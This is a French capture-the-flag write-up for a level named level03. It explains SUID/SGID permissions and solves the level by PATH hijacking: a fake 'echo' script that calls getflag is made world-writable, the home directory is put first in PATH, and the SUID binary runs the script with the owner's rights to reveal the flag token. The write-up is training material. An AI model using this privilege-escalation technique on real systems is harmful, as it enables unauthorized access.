# Fichiers et permissions

```bash
$> pwd
/home/user/level03
$> ls -la
-rwsr-sr-x 1 flag03  level03 8627 Mar  5  2016 level03*
```


# Droits SUID & GUID

Le s minuscule pour les permissions user et group indique que l'executable level03 a les bits de permission SUID (Set User ID) et GUID ( ou SGID pour Set Group ID) actifs.

1. SUID

Un executable SUID aura, lors de son execution, les droits du proprietaire du fichier (ici flag03), quel que soit le user qui le lance.

2. GUID

Un executable GUID aura, lors de son execution, la propriete de groupe du fichier (ici level03), quel que soit le user qui le lance. On peut aussi set le bit GUID sur un repertoire. Dans ce cas ci, tout fichier ou repertoire cree dans ce dossier aura la propriete de groupe de ce dossier, plutot que celle du user.


# Analyse du fichier

```bash
$> ./level03
Exploit me
$> ./level03 argument
Exploit me
```

On note que l'on peut lire le contenu de l'executable.

```bash
$> strings level03
...
/usr/bin/env echo Exploit me
...
```

On remarque que notre programme appelle la commande echo via l'environnement.
On sait que l'executable possede les droits de flag03 lors de son execution.


# Solution

Pour executer echo via l'env, le programme va chercher dans la variable d'environnement PATH. Il va la lire de gauche a droite et executer le premier executable nomme echo.

On va donc creer un script nomme echo qui execute getflag.

```bash
$> chmod 777 .
$> echo "getflag" > echo && chmod 777 echo
$> ./echo
Check flag.Here is your token : 
Nope there is no token here for you sorry. Try again :)
```

Notre script lance bien getflag. Ici on le lance en tant que level03 donc ca ne fonctionne pas.
Les chmod sont importants pour pouvoir creer un fichier dans notre home et pour que notre script puisse etre execute par n'importe qui.

Il nous suffit maintenant de modifer PATH pour y prefixer l'emplacement de notre script, a savoir notre home.

```bash
$> export PATH="/home/user/level03:$PATH"
$> echo $PATH
/home/user/level03:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games
$> ./level03
Check flag.Here is your token : qi0maab88jeaj46qoumi7maus
```

L'executable level03 va chercher dans PATH pour executer echo, va tomber sur notre script qui va executer getflag avec les droits de flag03, nous donnant le flag pour level04.


# Websites

https://fr.wikipedia.org/wiki/Permissions_UNIX
https://docs.samnas.fr/CTF/SHC%202025/SUID%20Bit/